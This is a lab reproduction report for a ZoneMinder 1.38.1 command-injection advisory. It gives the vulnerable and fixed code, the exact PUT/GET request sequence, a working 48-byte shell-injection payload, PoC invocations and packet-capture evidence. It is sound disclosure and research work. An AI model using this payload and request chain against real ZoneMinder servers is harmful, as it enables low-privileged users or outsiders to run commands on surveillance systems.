# GHSA-pfph-4j9j-7cv7 / ZoneMinder — RCE from an account whose only right is `Events=Edit`

Lab: `zoneminder-1.38/` (this directory). Builds: ZoneMinder **1.38.1** (vulnerable)
and **1.38.5** (fixed). Debian bookworm, x86_64 host, Docker.

**No CVE was assigned for this issue.** The GHSA identifier is the only one that
exists, so it is what this report and its reproducer are named after.

---

## 1. Summary

A user whose only permission is **Events=Edit** — no `System`, no administrator — can
execute OS commands as the web-server user in two steps:

1. **write.** `PUT /zm/api/events/<id>.json` with `Event[DefaultVideo]=…`. In 1.38.1
   `EventsController::edit()` gates on `$user->Events() == 'Edit'` and the
   per-monitor *view* ACL. It never checks `System`, and it does not field-filter
   `DefaultVideo`.
2. **trigger.** `GET /zm/index.php?view=request&request=event&action=video` needs
   only `canView('Events')`. It shells out to `zmvideo.pl`, which re-reads the row
   and rebuilds its own command with `DefaultVideo` interpolated **unquoted**. A bare
   `;` is enough — there is no quote to break out of.

The account used here is the lab's seeded `lowpriv`/`lowpriv`, which has
`Events=Edit` and `System=None`.

CWE-78 / CWE-269 (improper privilege management). No CVSS vector is asserted.

## 2. Affected product and version

| | |
|---|---|
| Product | ZoneMinder |
| Affected | 1.38.1 |
| Fixed | 1.38.5 |
| GHSA | GHSA-pfph-4j9j-7cv7 |
| CVE | **none assigned** |

## 3. Vulnerable code fragment

The command is built in `scripts/ZoneMinder/lib/ZoneMinder/Event.pm`, 1.38.1
line ~333, inside `createVideo()`:

```perl
my $command = $Config{ZM_PATH_FFMPEG}
." -y -r $frame_rate "
  .$Config{ZM_FFMPEG_INPUT_OPTIONS}
.' -i ' . ( $$self{DefaultVideo} ? $$self{DefaultVideo} : '%0'.$Config{ZM_EVENT_IMAGE_DIGITS} .'d-capture.jpg' )
   .join(' ', map { ' -vf '.$_ } @transforms)
   ." -s $video_size "
  .$Config{ZM_FFMPEG_OUTPUT_OPTIONS}
." '$video_file' > ffmpeg.log 2>&1"
  ;
Debug($command);
my $output = qx($command);
```

`$$self{DefaultVideo}` is interpolated with no quoting at all. Note what is quoted
and what is not: the *output* filename is inside single quotes, but the *input* is
bare. A `;` in the input therefore ends the whole command line.

Two properties matter beyond the missing quoting:

- It is `qx()`, so the string goes through a shell. This is what makes `;` syntax
  rather than a literal character passed to ffmpeg.
- The shell runs the injected command **before** ffmpeg starts, so the injection
  works even when ffmpeg subsequently fails for want of input frames — which, in a
  lab with no real recordings, it always does.

The 1.38.5 change replaces the string with an argument list and forks/execs it with
no shell:

```perl
(my $input_file = $$self{DefaultVideo} // '') =~ s{.*[/\\]}{}s;
$input_file = '%0'.$Config{ZM_EVENT_IMAGE_DIGITS}.'d-capture.jpg' if !$input_file;

my @command = (
  $Config{ZM_PATH_FFMPEG},
  '-y', '-r', $frame_rate,
  grep { $_ ne '' } split(/\s+/, $Config{ZM_FFMPEG_INPUT_OPTIONS}),
  '-i', $input_file,
  (map { ('-vf', $_) } @transforms),
  '-s', $video_size,
  grep { $_ ne '' } split(/\s+/, $Config{ZM_FFMPEG_OUTPUT_OPTIONS}),
  $video_file,
);

Debug('Executing: '.join(' ', @command));
my $pid = fork();
...
```

There is no shell, so nothing in `DefaultVideo` can be shell syntax.

### The write side, and the two other fixes in 1.38.5

`EventsController::edit()` in 1.38.5 gains a per-monitor ACL check:

```php
$EventObj = new ZM\Event($event['Event']);
if ( !$EventObj->canEdit() ) {
  throw new UnauthorizedException(__('Insufficient Privileges'));
  return;
}
```

and the API model gains a validation rule on the field itself
(`web/api/app/Model/Event.php`):

```php
public $validate = array(
  'DefaultVideo' => array(
    'rule' => array('custom', '/^(?!\.\.?$)[^\/\\\\\x00]+$/D'),
    'allowEmpty' => true,
    'message' => 'DefaultVideo must be a filename without a path',
  ),
);
```

Measured, that rule rejects a value containing `/` and **accepts** one containing
`;`:

```
Event[DefaultVideo]=a.mp4;id>x      ->  {"message":"Saved"}
Event[DefaultVideo]=a.mp4;id>/x     ->  {"message":"Error"}
```

So the regex is about path separators, not about shell metacharacters. It closes the
*file-write* consequence of the field; the shell-removal in `Event.pm` is what closes
the command execution. Both were measured, separately, and the report does not
attribute the fix to one alone.

**The write returns HTTP 200 even when it fails.** 1.38.5 answers a rejected value
with status 200 and `{"message":"Error"}`. A reproducer that checked only the status
code would report a successful write on the fixed build. This one checks the body,
and that is not a stylistic choice.

## 4. Attack path

1. Authenticate as an `Events=Edit` account.
2. `PUT /zm/api/events/1.json` with
   `user=…&pass=…&Event[DefaultVideo]=a.mp4;id>/var/cache/zoneminder/cache/rce;#x`.
3. `GET /zm/index.php?view=request&request=event&action=video&id=1&
   videoFormat=mp4&rate=100&scale=100`.
4. `zmvideo.pl` rebuilds the command with the stored value and runs it through
   `qx()`; the injected `id` runs and its output is redirected to a file.

## 5. Payload used

```
a.mp4;id>/var/cache/zoneminder/cache/rce_pfph;#x        (48 bytes)
```

Constraints, none of which are in the advisory — all found by measurement:

- `events.DefaultVideo` is `varchar(64)`, so the payload *and* its redirection must
  fit in 64 bytes. The lab's `--outfile` is one of the shortest paths `www-data` can
  write.
- `zmvideo.pl` rejects `rate < 0.25`, and the web UI divides the `rate` parameter by
  100 — so the request must send `rate=100` to arrive as `1.00`.
- The event needs at least two `Frames` rows with different `Delta` values, because
  `zmvideo.pl` derives `FullLength` as `max(Delta)-min(Delta)` and divides by it. The
  lab image seeds frames 1 and 2.

## 6. Reproduction

`docker exec` is used to read the marker file back out. That is the only way to see a
file inside the container without publishing another port, and it means this PoC
needs a container — `--container` when pointing at a lab started elsewhere.

```bash
python3 poc/GHSA-pfph-4j9j-7cv7.py --expect 1.38.1 --image topsec/zoneminder:1.38.1
python3 poc/GHSA-pfph-4j9j-7cv7.py --expect 1.38.5 --image topsec/zoneminder:1.38.5
python3 poc/GHSA-pfph-4j9j-7cv7.py --expect 1.38.1 --target http://127.0.0.1:8099 --container zmv
```

Measured, one run each:

```
1.38.1
  control   admin PUT a plain filename          saved        saved        OK
  write     lowpriv PUT Event[DefaultVideo]     saved        saved        OK
  trigger   GET action=video (lowpriv)          executed     executed     OK
HEADLINE : CONFIRMED -- a user with only Events=Edit wrote DefaultVideo through the
           API and zmvideo.pl executed it: uid=33(www-data) gid=33(www-data) …

1.38.5
  control   admin PUT a plain filename          saved        saved        OK
  write     lowpriv PUT Event[DefaultVideo]     refused      refused      OK
  trigger   GET action=video (lowpriv)          not executed not executed OK
HEADLINE : CONFIRMED -- the low-privileged write is refused and the trigger produces
           no execution on the fixed build
```

Three rows, and each one is doing a job:

- **control** — a plain filename saves on both builds, so a refusal in the write row
  is about the payload and not about the endpoint being broken for `admin` too.
- **write** — the privilege question: can an `Events=Edit` account set the field.
- **trigger** — the execution question, and the only row that asserts a command ran.

On 1.38.5 the write row passing is `refused`, so the trigger row cannot distinguish
"no execution because the shell was removed" from "no execution because nothing was
stored". That is a real limit of the fixed-build run and is why section 8 states
which layer each measurement covers.

## 7. Evidence

`captures/GHSA-pfph-4j9j-7cv7.pcap` — one full run against 1.38.1, host `dumpcap`,
122 packets.

```
tshark -r captures/GHSA-pfph-4j9j-7cv7.pcap -Y 'http.request' \
       -T fields -e frame.number -e http.request.method -e http.request.uri
6    POST /zm/index.php?view=login
32   PUT  /zm/api/events/1.json                       <- control write (admin)
80   PUT  /zm/api/events/1.json                       <- lowpriv write
116  GET  /zm/index.php?view=request&request=event&action=video&id=1&…
```

The injected value is in the capture in clear text, frame 80:

```
tshark -r captures/GHSA-pfph-4j9j-7cv7.pcap -Y 'frame.number==80' \
       -T fields -e urlencoded-form.value
lowpriv,lowpriv,a.mp4;id>/var/cache/zoneminder/cache/rce_pfph;#x
```

The command's output is *not* in the capture: it is written to a file inside the
container and read back with `docker exec`, which is not on the wire. The capture is
evidence for the request and the write; the `uid=` line quoted in section 6 comes
from the container, and the report says which is which rather than implying the
capture shows both.

## 8. Fidelity and gaps

Genuine vendor code: the ZoneMinder package on both builds, unmodified. `zmvideo.pl`
and `Event.pm` are the vendor's; the lab does not reimplement video generation.

### What the differential does and does not show

It shows the write succeeding on 1.38.1 and being refused on 1.38.5, and execution
happening on 1.38.1 only. It does **not** show the `Event.pm` layer working
independently on 1.38.5, because the write is already refused by the time the trigger
runs. Isolating that layer would mean writing the row directly into the database as
`admin` on 1.38.5 and then triggering — which was not done, and is the obvious next
measurement for anyone who wants to know whether a deployment that skips the ACL fix
is still protected by the shell removal.

This limitation is stated rather than papered over: the fixed-build "not executed"
row is consistent with either defence and the lab cannot separate them.

### Note on the low-privileged account and the API

On 1.38.5 the `lowpriv` account is refused `GET /api/configs/viewByName/…` with 401,
while `admin` is allowed. That is a separate tightening in 1.38.5 and has nothing to
do with this advisory. It matters only because the original PoC used that endpoint as
its reachability check and therefore reported a misleading FAIL on the fixed build —
"not vulnerable" would have been the wrong reading of "the probe endpoint is closed".
The reproducer here probes `host/getVersion`, which both levels can reach, and
aborts with an explanation if the account cannot reach the API at all.

### Not covered

- **The `Event.pm` layer in isolation**, as above.
- **`Name` as the injection vector.** The 1.38.5 commit message for this area says a
  single quote in `Name` escaped the quoting around `$video_file`. That is a second
  route to the same shell and it was not exercised here.
- **Persistence.** `DefaultVideo` stays in the row after the PoC runs; a real attacker
  would leave it in place. The lab does not test whether a later, unrelated video
  generation re-triggers it — it would.
- **Which accounts exist in a real deployment.** The lab seeds `lowpriv`; whether real
  installations hand out `Events=Edit` as freely is deployment-specific.

## 9. Remediation

Upgrade to 1.38.5. The durable fix is the one in `Event.pm`: build the command as an
argument list and never involve a shell. The validation rule and the ACL check reduce
the reachable set, but a field added later that also reaches a command string would
reintroduce the problem; a missing shell cannot.
